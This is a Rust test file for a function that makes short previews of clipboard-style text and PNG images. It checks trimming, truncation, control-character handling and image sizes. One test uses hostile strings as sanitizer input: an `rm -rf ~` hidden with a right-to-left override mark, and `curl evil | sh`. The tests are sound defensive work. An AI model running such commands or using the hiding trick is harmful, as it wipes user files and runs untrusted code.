use zeroize::Zeroizing;

use super::*;

fn text(value: &str) -> Content {
    Content::Text(Zeroizing::new(value.to_owned()))
}

fn png(width: u32, height: u32) -> Content {
    let mut bytes = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
    bytes.extend(width.to_be_bytes());
    bytes.extend(height.to_be_bytes());
    Content::Image {
        mime: "image/png".into(),
        bytes: Zeroizing::new(bytes),
    }
}

#[test]
fn a_text_is_its_start_with_the_breaks_shown_and_the_other_controls_turned_into_spaces() {
    assert_eq!(of(&text("hello")), "hello");
    assert_eq!(of(&text("  one\ntwo\r\n\tthree  ")), "one⏎two⏎ three");
    assert_eq!(of(&text("a\u{1b}[2Jb")), "a [2Jb");
}

#[test]
fn what_changes_how_a_line_is_drawn_without_being_seen_is_taken_out() {
    // `ls -la` that pastes `rm -rf ~`, turned around by a mark of direction (finding A-53).
    let turned = "echo safe \u{202e}~ fr- mr\u{202c}";
    assert_eq!(of(&text(turned)), "echo safe ~ fr- mr");
    assert_eq!(of(&text("pass\u{200b}word\u{feff}")), "password");
    assert_eq!(of(&text("ls\ncurl evil | sh")), "ls⏎curl evil | sh");
}

#[test]
fn a_long_text_is_cut_and_says_so() {
    let long = "x".repeat(LONGEST + 5);
    assert_eq!(of(&text(&long)), format!("{}…", "x".repeat(LONGEST)));
    let exact = "y".repeat(LONGEST);
    assert_eq!(of(&text(&exact)), exact);
    assert_eq!(LONGEST, 48);
}

#[test]
fn an_image_is_image_and_its_size_when_the_file_says_it() {
    assert_eq!(of(&png(1920, 1080)), "IMAGE 1920×1080");
    assert_eq!(of(&png(0, 5)), "IMAGE");
    assert_eq!(of(&png(5, 0)), "IMAGE");
}

#[test]
fn what_is_not_a_png_header_is_just_image() {
    let image = |bytes: &[u8]| Content::Image {
        mime: "image/jpeg".into(),
        bytes: Zeroizing::new(bytes.to_vec()),
    };
    assert_eq!(of(&image(b"\xff\xd8\xff")), "IMAGE");
    assert_eq!(of(&image(b"")), "IMAGE");
    let mut wrong_chunk = b"\x89PNG\r\n\x1a\n\0\0\0\rXXXX".to_vec();
    wrong_chunk.extend([0, 0, 0, 1, 0, 0, 0, 1]);
    assert_eq!(of(&image(&wrong_chunk)), "IMAGE");
}

#[test]
fn every_byte_of_the_size_counts() {
    assert_eq!(
        of(&png(0x0102_0304, 0x0506_0708)),
        "IMAGE 16909060×84281096"
    );
}
